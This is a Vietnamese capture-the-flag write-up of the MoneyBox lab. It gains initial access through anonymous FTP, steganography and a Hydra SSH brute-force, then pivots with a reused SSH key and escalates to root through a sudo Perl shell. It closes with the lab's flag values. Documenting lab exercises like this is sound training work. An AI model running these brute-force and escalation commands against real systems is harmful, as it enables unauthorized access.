# MoneyBox

![](images/money_box.png)

![](images/lab_description.png)

**Target:** Lab này yêu cầu chúng ta **enumerate** trang web và tìm ra thư mục ẩn, sau đó lấy `secret key` và từ đó `brute-force SSH` để tìm tài khoản và mật khẩu hợp lệ để login bằng SSH vào được. Sau khi vào được thì **exploit SUID binary** để leo thang đặc quyền lên **`root`**.

## 1. Recon & Vulnerability Assessment

### Quét cổng bằng Nmap

Đầu tiên, mình dùng Nmap để xác định những cổng đang mở trên máy mục tiêu.

```bash
nmap -sS -p- -T4 -n --min-rate 500 <IP>
```

![](images/nmap.png)

| Cổng | Trạng thái | Dịch vụ |
| --- | --- | --- |
| `21/tcp` | `open` | FTP |
| `22/tcp` | `open` | SSH |
| `80/tcp` | `open` | HTTP |

> Mình bắt đầu từ cổng `80` để xem trang web có thông tin gì liên quan đến lab. Trang chủ chưa cho mình manh mối để đi tiếp, nên mình chuyển sang dò đường dẫn.

![](images/first_page.png)

### Dò đường dẫn và kiểm tra source HTML

Mình dùng Gobuster để tìm các đường dẫn không xuất hiện trên trang chủ. Đây là cú pháp tham khảo.

```bash
gobuster dir -u "http://$TARGET_IP/" -w /usr/share/dirbuster/wordlists/directory-list-2.3-medium.txt
```

> Gobuster tìm thấy thư mục **`/blogs/`**.

![](images/blogs_found.png)

Mình mở `/blogs/` rồi dùng **View Page Source** để xem mã nguồn HTML. Ở cuối source, mình thấy tên đường dẫn **`S3cr3t-T3xt`**. Mình thử mở đường dẫn này từ thư mục gốc của website. Khi xem source trang mới, mình tìm thấy một chuỗi được ghi là **secret key**.

![](images/second_page.png)

![](images/third_page.png)

Tại thời điểm đó, mình đã có chuỗi bí mật nhưng chưa biết nó dùng cho bước nào. Vì Nmap cũng phát hiện FTP, mình chuyển sang kiểm tra xem dịch vụ này có cung cấp tệp nào liên quan không.

### Kiểm tra FTP và tải ảnh

Mình kết nối FTP và thử đăng nhập bằng tài khoản `anonymous`. Máy chủ cho đăng nhập mà không yêu cầu mình nhập mật khẩu.

```bash
ftp <IP>
```

Trong phiên FTP, mình liệt kê tệp rồi tải ảnh `trytofind.jpg` về máy.

```text
ls
get trytofind.jpg
```

![](images/ftp_logi.png)

### Phân tích ảnh bằng ExifTool và Steghide

Mình kiểm tra metadata trước để xem ảnh có chứa mô tả, comment hoặc thông tin nào giúp đi tiếp không.

```bash
exiftool trytofind.jpg
```

![](images/exiftool.png)

> Kết quả ExifTool không cho mình manh mối đáng chú ý.

Bước tiếp theo là kiểm tra xem ảnh có chứa dữ liệu được giấu bằng **steganography** hay không. Mình dùng Steghide và nhập chuỗi tìm được trong source HTML khi chương trình hỏi passphrase.

```bash
steghide extract -sf trytofind.jpg
```

![](images/steghide.png)

> Steghide trích xuất thành công file **`data.txt`**.

Nội dung file `data.txt` :

```bash
Hello.....  renu
I tell you something Important.Your Password is too Week So Change Your Password
Don't Underestimate it.......
```

> Đoạn văn trong file có lời chào nhắc đến **`renu`** và gợi ý rằng tài khoản này dùng mật khẩu yếu.

## 2. Initial Access

### Xác nhận tài khoản `renu` qua SSH

Cổng `22` đã mở từ lần quét đầu. Sau khi có tên `renu` và gợi ý về mật khẩu yếu, mình dùng Hydra với wordlist `rockyou.txt` để kiểm tra mật khẩu SSH của tài khoản này trong lab.

```bash
hydra -l renu -P /usr/share/wordlists/rockyou.txt ssh://<IP> -s 22
```

![](images/hydra.png)

> Hydra tìm được một mật khẩu hợp lệ. Mình dùng mật khẩu đó để đăng nhập SSH thành công dưới quyền **`renu`**.

![](images/renu_login.png)

### Kiểm tra thư mục home và quyền sudo

Sau khi vào được máy, mình  xem `renu` có quyền gì qua sudo.

```bash
sudo -l
```

![](images/sudo_l.png)

Kết quả `sudo -l` chưa cho mình hướng đi tiếp. Mình xem thử các danh sách tệp ẩn từ `ls -la`, mình thấy `.bash_history` và mở ra để xem có thao tác nào liên quan đến các tài khoản khác không.

```bash
ls -la
cat .bash_history
```

![](images/bash_history.png)

Nội dung file `.bash_history` :

```bash
cler
ls
ls -la
cd /home
ls
clear
cd
ls
ls -la
exit
clear
ls
ls -la
cd /home
ls
cd lily
ls
ls -la
clear
cd
clear
ssh-keygen -t rsa
clear
cd .ssh
ls
ssh-copy-id lily@192.168.43.80
clear
cd
cd -
ls -l
chmod 400 id_rsa
ls -l
ssh -i id_rsa lily@192.168.43.80
clear
ssh -i id_rsa lily@192.168.43.80
cd
clear
cd .ssh/
ls
ssh -i id_rsa lily@192.168.43.80
su lily
clear
cd
sudo apt install openssh
sudo apt update
sudo apt install openssh-server
sudo service ssh start
sudo service ssh status
clear
cd /etc/
ls
cd ssh
ls
nano ssh_config 
ls
nano sshd_config 
clear
cd
ls
ls -la
chsh bash
chsh
clear
su root
clear
sudo apt install openssh
su root
exit
```

> Trong lịch sử có một lệnh `ssh-copy-id` nhắm tới tài khoản **`lily`**.

Dòng này gợi ý rằng khóa công khai tương ứng với một khóa của `renu` có thể đã được thêm vào danh sách khóa được phép đăng nhập của `lily`. Mình thử xác thực vào `lily` qua SSH trên cùng máy, dùng khóa riêng có sẵn trong phiên `renu`.

![](images/lily_login.png)

> SSH chấp nhận khóa và mình vào được phiên của **`lily`**.

→ Lần đăng nhập này xác nhận khóa của `renu` có thể dùng để xác thực vào `lily`. Dòng `ssh-copy-id` trong lịch sử là manh mối dẫn mình tới phép thử đó.

## 3. Privilege Escalation

### Kiểm tra quyền sudo của `lily`

Sau khi chuyển sang `lily`, mình chạy lại cùng lệnh kiểm tra quyền sudo.

```bash
sudo -l
```

![](images/sudo_l_lily.png)

> Kết quả cho thấy `lily` được phép chạy **Perl** với quyền `root` và tùy chọn **`NOPASSWD`**.

Perl là trình thông dịch có thể khởi chạy tiến trình khác. Khi `sudo` chạy Perl dưới quyền `root`, tiến trình mà Perl khởi chạy cũng có thể mang quyền đó. Trong lab, mình xác nhận tác động bằng cách mở một shell thông qua Perl và kiểm tra danh tính của phiên mới.

```bash
sudo perl -e 'exec "/bin/sh"'
```

![](images/root_access.png)

> Kết quả xác nhận shell đang chạy dưới quyền **`root`**.

## 4. Result

Cuối cùng, mình đọc `local.txt` trong thư mục home của `renu` và `proof.txt` trong `/root`.

```bash
cat /home/renu/local.txt
cat /root/proof.txt
```

![](images/flag.png)

## 🚩 Flags

- `local.txt` — **b43123d8d723cfc33e615653a85de833**
- `proof.txt` — **0f4c48696d70da6f649bca745f006081**